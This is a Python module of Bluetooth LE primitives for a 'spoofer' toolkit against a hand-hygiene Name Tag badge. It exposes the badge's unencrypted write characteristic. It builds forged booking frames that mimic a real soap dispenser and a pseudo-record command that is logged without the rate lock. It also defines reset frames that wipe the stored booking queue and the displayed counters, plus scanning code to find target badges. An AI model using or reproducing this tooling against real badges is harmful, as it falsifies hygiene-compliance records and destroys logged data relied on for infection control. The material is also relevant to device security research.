"""
Shared Name Tag BLE primitives — single source of truth for the spoofer tooling.

The constants and functions here are lifted verbatim from the live-tested CLI
scripts (nametag_spoofer.py, nametag_drain.py) so the web app and the CLIs share
exactly one implementation of the protocol. Nothing here is new behaviour.

Protocol (DiSH-O-Klin Name Tag, Logic Way GmbH firmware):
  - Service 0xABCD, write char 0xBEEF (open / unencrypted), read char 0xFEEB.
  - CMD_NEW_BOOKING (0xA1): 21-byte booking record -> logged, bumps the on-device
    counter, subject to the ~31 s STATUS_DISINFICTION lock.
  - CMD_SET_USER (0xA5): pseudo-record -> logged WITHOUT the lock, does not bump
    the visible counter. Sparse signature (dispenser_id zeros + de ad marker).
  - CMD_RD_BOOKING (0xA2): load oldest record into tx_buf (read back over 0xFEEB).
  - CMD_DEL_BOOKING (0xA3): pop oldest, load next into tx_buf.
"""

import asyncio
import time
from datetime import datetime

from bleak import BleakScanner
from bleak.backends.device import BLEDevice
from bleak.backends.scanner import AdvertisementData

# ---- GATT identifiers --------------------------------------------------------
NAMETAG_NAME = "Name Tag"
SVC_UUID  = "0000abcd-1212-efde-1523-785fef13d123"
CHR_WRITE = "0000beef-1212-efde-1523-785fef13d123"
CHR_READ  = "0000feeb-1212-efde-1523-785fef13d123"

# ---- command bytes -----------------------------------------------------------
CMD_NEW_BOOKING    = 0xA1   # CMD_WR_BOOKING_RECORD
CMD_RD_BOOKING     = 0xA2   # load oldest record into tx_buf (read back on 0xFEEB)
CMD_DEL_BOOKING    = 0xA3   # pop oldest, load next into tx_buf
CMD_SET_USER       = 0xA5
CMD_RESET_BOOKINGS = 0xB1   # CMD_RESET_BOOKING_DATA — wipes the whole flash queue
CMD_RESET_COUNTERS = 0xB2   # CMD_RESET_COUNTERS — clears the on-screen day/week/month counters

# Pseudo-record marker bytes -> dispenser_id[6]=HI, [7]=LO (firmware byte order).
PSEUDO_MARK_LO = 0xAD
PSEUDO_MARK_HI = 0xDE
SET_USER_FRAME = bytes([CMD_SET_USER, PSEUDO_MARK_LO, PSEUDO_MARK_HI])

# Both reset commands require the 0xBE 0xEF guard (ble_svc_name_tag.c:559-573).
RESET_BOOKINGS_FRAME = bytes([CMD_RESET_BOOKINGS, 0xBE, 0xEF])
RESET_COUNTERS_FRAME = bytes([CMD_RESET_COUNTERS, 0xBE, 0xEF])

# ---- dispenser identity baked into the legitimate booking frame --------------
VERSION_MAJOR = 1
VERSION_MINOR = 1
VERSION_BUILD = 1057   # from soap_dispenser/config/buildversion.h
DEFAULT_DISPENSER_ID = bytes.fromhex("deadbeefdeadbeef")

MAX_DRAIN = 300   # safety cap for the verify drain

# ---- recent-sightings cache --------------------------------------------------
# macOS CoreBluetooth reports a peripheral only on first discovery and won't
# re-report it for a while, and bleak exposes no AllowDuplicates option on macOS
# (only BlueZ does). So a scan run right after a good one comes back empty. This
# cache lets an operation connect to a badge we saw moments ago without a fresh,
# flaky re-scan — and keeps the Scan picker stable across back-to-back presses.
_seen: dict[str, tuple[BLEDevice, AdvertisementData, float]] = {}
SIGHTING_TTL = 120.0   # seconds a sighting stays usable


def _remember(device: BLEDevice, adv: AdvertisementData) -> None:
    _seen[device.address.upper()] = (device, adv, time.monotonic())


def _recent_device(addr: str | None) -> BLEDevice | None:
    if not addr:
        return None
    hit = _seen.get(addr.upper())
    if hit and (time.monotonic() - hit[2]) < SIGHTING_TTL:
        return hit[0]
    return None


def ts() -> str:
    return datetime.now().strftime("%H:%M:%S.%f")[:-3]


def build_booking_frame(
    dispenser_id: bytes,
    batt_percent: int = 100,
    config_version: int = 0x0000,
    status: int = 0x00,
    batt_mv: int = 3000,
    anon_count: int = 0,
) -> bytes:
    """21-byte CMD_NEW_BOOKING frame, byte-for-byte identical to the real dispenser."""
    assert len(dispenser_id) == 8, "dispenser id must be 8 bytes"
    buf = bytearray(21)
    buf[0] = CMD_NEW_BOOKING
    buf[1:9] = dispenser_id
    buf[9] = batt_percent & 0xFF
    buf[10] = (config_version >> 8) & 0xFF
    buf[11] = config_version & 0xFF
    buf[12] = VERSION_MAJOR
    buf[13] = VERSION_MINOR
    buf[14] = (VERSION_BUILD >> 8) & 0xFF
    buf[15] = VERSION_BUILD & 0xFF
    buf[16] = status & 0xFF
    buf[17] = (batt_mv >> 8) & 0xFF
    buf[18] = batt_mv & 0xFF
    buf[19] = (anon_count >> 8) & 0xFF
    buf[20] = anon_count & 0xFF
    return bytes(buf)


def classify(buf: bytes) -> str:
    """Human-readable origin of a drained record (verbatim from nametag_drain.py)."""
    if len(buf) < 12:
        return "short"
    disp_id = buf[4:12]
    if not any(buf):
        return "empty"
    if disp_id == bytes.fromhex("deadbeefdeadbeef"):
        return "deadbeef (CMD_WR_BOOKING)"
    if disp_id == bytes.fromhex("000000000000dead"):
        return "set_user  (CMD_SET_USER)"
    if disp_id == bytes.fromhex("31a8b95bd9955dd2"):
        return "legacy 2017 (real dispenser)"
    return f"other [{disp_id.hex()}]"


def category(buf: bytes) -> str:
    """Stable category key for tallying (UI-friendly)."""
    if len(buf) < 12:
        return "short"
    if not any(buf):
        return "empty"
    disp_id = buf[4:12]
    if disp_id == bytes.fromhex("deadbeefdeadbeef"):
        return "deadbeef"
    if disp_id == bytes.fromhex("000000000000dead"):
        return "set_user"
    if disp_id == bytes.fromhex("31a8b95bd9955dd2"):
        return "legacy"
    return "other"


async def find_nametag(requested_addr: str | None,
                       scan_s: float = 15.0,
                       early_exit: bool = True) -> BLEDevice | None:
    """Scan for Name Tags and return one device. If `requested_addr` is given,
    stop as soon as it appears.

    Checks the recent-sightings cache first: if we saw the requested badge in the
    last SIGHTING_TTL seconds (e.g. from the Scan button), reuse it instead of a
    fresh scan — macOS often won't re-report a just-seen peripheral, so re-scanning
    to relocate it before an attack/verify was the unreliable step. Otherwise runs
    a multi-pass scan (re-creating the scanner each pass to re-arm first-discovery).
    """
    cached = _recent_device(requested_addr)
    if cached is not None:
        return cached

    found: dict[str, tuple[BLEDevice, AdvertisementData]] = {}
    done = asyncio.Event()

    def cb(device: BLEDevice, adv: AdvertisementData):
        name = (adv.local_name or device.name or "").strip()
        if name.lower() == NAMETAG_NAME.lower():
            _remember(device, adv)
            prev = found.get(device.address)
            if prev is None or adv.rssi > prev[1].rssi:
                found[device.address] = (device, adv)
            if (early_exit and requested_addr
                    and device.address.upper() == requested_addr.upper()):
                done.set()

    n_passes = max(2, round(scan_s / 3.0))
    per_pass = scan_s / n_passes
    for _ in range(n_passes):
        async with BleakScanner(cb, scanning_mode="active"):
            try:
                await asyncio.wait_for(done.wait(), timeout=per_pass)
            except asyncio.TimeoutError:
                pass
        if done.is_set():   # requested badge seen — connect without further scanning
            break

    if requested_addr is not None:
        for addr, (dev, _) in found.items():
            if addr.upper() == requested_addr.upper():
                return dev
        return _recent_device(requested_addr)   # last resort: a still-recent sighting
    if not found:
        return None
    return max(found.values(), key=lambda v: v[1].rssi)[0]


async def scan_nametags(scan_s: float = 8.0) -> list[dict]:
    """Discover all advertising Name Tags. Returns dicts sorted by RSSI (strongest first).

    Runs the scan as several shorter passes and merges the results. macOS
    CoreBluetooth coalesces duplicate advertisements — Bleak scans with
    AllowDuplicates off (CentralManagerDelegate calls
    scanForPeripheralsWithServices_options_ with options=None), so discovery is
    effectively edge-triggered per device. A badge the OS cached from a previous
    scan or from one of this tool's many connect cycles may not re-fire within a
    single window, so a lone short scan can miss one of two nearby badges.
    Separate passes re-arm first-discovery and recover badges any one pass drops.
    """
    found: dict[str, AdvertisementData] = {}

    def cb(device: BLEDevice, adv: AdvertisementData):
        name = (adv.local_name or device.name or "").strip()
        if name.lower() == NAMETAG_NAME.lower():
            _remember(device, adv)
            prev = found.get(device.address)
            if prev is None or adv.rssi > prev.rssi:
                found[device.address] = adv

    n_passes = max(2, round(scan_s / 3.0))
    per_pass = scan_s / n_passes
    for _ in range(n_passes):
        async with BleakScanner(cb, scanning_mode="active"):
            await asyncio.sleep(per_pass)

    # Fold in still-recent sightings this scan happened to miss, so the picker
    # stays stable when macOS declines to re-report a just-seen badge.
    now = time.monotonic()
    have = {a.upper() for a in found}
    for addr_u, (dev, adv, t) in _seen.items():
        if addr_u not in have and (now - t) < SIGHTING_TTL:
            found[dev.address] = adv

    badges = []
    for addr, adv in sorted(found.items(), key=lambda kv: -kv[1].rssi):
        mfg = next((d.hex() for d in adv.manufacturer_data.values()), "")
        badges.append({
            "addr": addr,
            "rssi": adv.rssi,
            "name": (adv.local_name or "").strip() or NAMETAG_NAME,
            "mfg": mfg,
        })
    return badges
